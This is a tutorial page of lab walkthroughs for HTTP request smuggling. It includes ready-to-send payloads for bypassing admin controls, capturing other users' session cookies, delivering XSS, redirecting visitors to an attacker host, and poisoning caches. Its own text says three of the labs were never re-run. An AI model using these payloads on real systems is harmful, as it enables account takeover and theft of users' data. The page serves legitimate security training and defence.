[Home](../README.md) / [Web security](README.md) / HTTP and caching

# HTTP request smuggling

| Reference | Details |
|---|---|
| **Summary** | Front-end and back-end servers disagree on the boundaries of HTTP requests. |
| **Impact** | Bypass of front-end controls and capture of other users' requests. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-444](https://cwe.mitre.org/data/definitions/444.html) |
| **OWASP Top 10 (2025)** | A06 Insecure Design |
| **Where to test** | Reverse proxies, load balancers, CDNs, HTTP/2 to HTTP/1.1 conversion |
| **Tools** | HTTP Request Smuggler, Burp Suite |
| **Remediation** | Use HTTP/2 from end to end and reject ambiguous requests. |
| **Practice** | 12 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Before you start](#before-you-start) · [Labs: detection](#labs-detection) · [Labs: exploitation](#labs-exploitation) · [Mitigation](#mitigation)

## Description

Many sites have a front-end server that passes requests to a back-end server. If they measure the length of a request differently, part of one request can become the start of the next.

| Type | Front end uses | Back end uses |
|---|---|---|
| CL.TE | `Content-Length` | `Transfer-Encoding` |
| TE.CL | `Transfer-Encoding` | `Content-Length` |
| TE.TE | `Transfer-Encoding` | Also `Transfer-Encoding`, but one server can be made to ignore it with a disguised header |

> Smuggling can affect other users. Do not test it on a live site without clear permission.

## Impact

- Bypass of front-end security controls.
- Capture of other users' requests, including session cookies.
- Delivery of malicious content without user interaction.
- Cache poisoning that affects many users.

## Before you start

- In Repeater, switch from HTTP/2 to HTTP/1.
- Turn off **Update Content-Length** for TE.CL tests.
- End chunked requests with `0` and two line breaks (`\r\n\r\n`).
- Send the request twice. The effect appears in the second reply.

## Labs: detection

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Basic CL.TE</b></summary>

**Goal:** Make the back end see the method `GPOST`.

**Method:** The front end uses `Content-Length: 6` and forwards the full body. The back end stops at the `0` chunk and treats `G` as the start of the next request.

**Steps**

1. Send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

2. The second reply says `Unrecognized method GPOST`.

</details>

<details>
<summary><b>Lab 2: Basic TE.CL</b></summary>

**Goal:** Make the back end see `GPOST`.

**Method:** The front end processes the chunks. The back end reads only 4 bytes and treats the rest as a new request.

**Steps**

1. Turn off **Update Content-Length**.
2. Send this twice, including the two empty lines at the end:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

</details>

<details>
<summary><b>Lab 3: Disguised TE header</b></summary>

**Goal:** Make the back end see `GPOST`.

**Method:** Both servers support chunked encoding, but an obfuscated second header causes one of them to ignore it.

**Steps**

1. Use the same request as in the TE.CL lab.
2. Write the header twice:

```http
Transfer-Encoding: chunked
Transfer-encoding: cow
```

3. Send it twice.

</details>

<details>
<summary><b>Lab 4: Confirm CL.TE</b></summary>

**Goal:** Prove the flaw with a "not found" page.

**Method:** A smuggled request for a non-existent page changes the response to the next request.

**Steps**

1. Send this twice. The second reply is a 404:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

</details>

<details>
<summary><b>Lab 5: Confirm TE.CL</b></summary>

**Goal:** Prove the flaw with a "not found" page.

**Method:** The smuggled request is placed inside a chunk, and the next request receives its response.

**Steps**

1. Turn off **Update Content-Length** and send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

</details>

## Labs: exploitation

<details>
<summary><b>Lab 6: Bypass front-end rules (CL.TE)</b></summary>

**Goal:** Delete `carlos`.

**Method:** The front end blocks `/admin` but does not process the smuggled request.

**Steps**

1. Smuggle `GET /admin` first. The reply says that only local users have access.
2. Add `Host: localhost`, and a body so that the next request doesn't cause a conflict.
3. Send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 139
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

</details>

<details>
<summary><b>Lab 7: Bypass front-end rules (TE.CL)</b></summary>

**Goal:** Delete `carlos`.

**Method:** The same bypass applies, with the request placed inside a chunk.

**Steps**

1. Turn off **Update Content-Length**.
2. Send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

The first line of the body is the length of the hidden part in hexadecimal. Recalculate it if you change anything.

</details>

<details>
<summary><b>Lab 8: Reveal headers added by the front end</b></summary>

**Goal:** Delete `carlos`.

**Method:** The front end adds a header with the client's IP address. The search function reflects it, so the header can be identified and forged.

**Steps**

1. Send this, then a normal request:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

2. The search result shows the start of the next request, including a header such as `X-abcdef-Ip`.
3. Use that name with a local address:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-abcdef-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

A login form that repeats the email address can be used in the same way.

</details>

<details>
<summary><b>Lab 9: Capture other users' requests</b></summary>

**Goal:** Steal a visitor's session cookie.

**Method:** An incomplete smuggled comment captures the next user's request as its content.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Post a comment and send the request to Repeater. Move `comment` to the end of the body.
2. Smuggle it with a large inner length. Leave **Update Content-Length** on for the outer request:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: SET-BY-BURP
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=YOUR-SESSION

csrf=YOUR-TOKEN&postId=5&name=Test&email=test%40example.com&website=&comment=test
```

3. Wait for a visitor, then reload the blog post. Part of their request is in the comment.
4. If the cookie is cut off, raise `400` a little and repeat. If nothing appears, lower it.
5. Use the cookie to open the victim's account.

</details>

<details>
<summary><b>Lab 10: Deliver reflected XSS</b></summary>

**Goal:** Show an alert to the next visitor.

**Method:** The `User-Agent` header is reflected. Request smuggling delivers the payload without user interaction.

**Steps**

1. Open a blog post and see that your `User-Agent` is in the form.
2. Send:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 164
Transfer-Encoding: chunked

0

GET /post?postId=10 HTTP/1.1
User-Agent: "/><script>alert(document.cookie)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

3. The next visitor gets the alert without clicking anything.

</details>

### Example: Turn an on-site redirect into an open redirect

**Goal:** Send the next visitor to your server.

**Method:** The redirect from `/home` to `/home/` is built from the `Host` header.

**Steps**

1. Smuggle a request with your host:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 59
Transfer-Encoding: chunked

0

GET /home HTTP/1.1
Host: attacker-website.com
Foo: X
```

2. The next visitor asks for a script and is redirected to you:

```http
HTTP/1.1 301 Moved Permanently
Location: https://attacker-website.com/home/
```

<details>
<summary><b>Lab 11: Web cache poisoning through smuggling</b></summary>

**Goal:** Make every visitor load your script.

**Method:** The smuggled redirect is stored by the cache as the response for a script file.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. The **Next post** link, `/post/next?postId=3`, redirects using the `Host` header.
2. On the exploit server, create the file `/post` with type `text/javascript` and `alert(document.cookie)`.
3. Smuggle this request. Leave **Update Content-Length** on:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: SET-BY-BURP
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: YOUR-EXPLOIT-SERVER.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

4. Straight afterwards, request `/resources/js/tracking.js`. If the reply redirects to your server, it is stored.
5. Repeat steps 3 and 4 until it works, then open the home page to check.

</details>

<details>
<summary><b>Lab 12: Web cache deception through smuggling</b></summary>

**Goal:** Read the administrator's API key.

**Method:** The victim's request for a static file receives their account page, which the cache stores.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Smuggle this several times. The victim's cookies are added to it:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: SET-BY-BURP
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Ignore: X
```

2. Open the home page in a private window.
3. In Burp, search all replies for `Your API Key`. It appears in one of the static files.
4. If it is missing, repeat. Then submit the key.

</details>

## Mitigation

- Use HTTP/2 from the front end all the way to the back end.
- Make both servers use the same rules for the length of a request.
- Reject unclear requests, such as those with both length headers, and close the connection.
- Don't reuse one back-end connection for different users if you can't fix the cause.
- Keep proxies and servers updated.

---

Previous: [Host header injection](35-host-header.md) | Next: [Web cache poisoning](37-web-cache-poisoning.md)
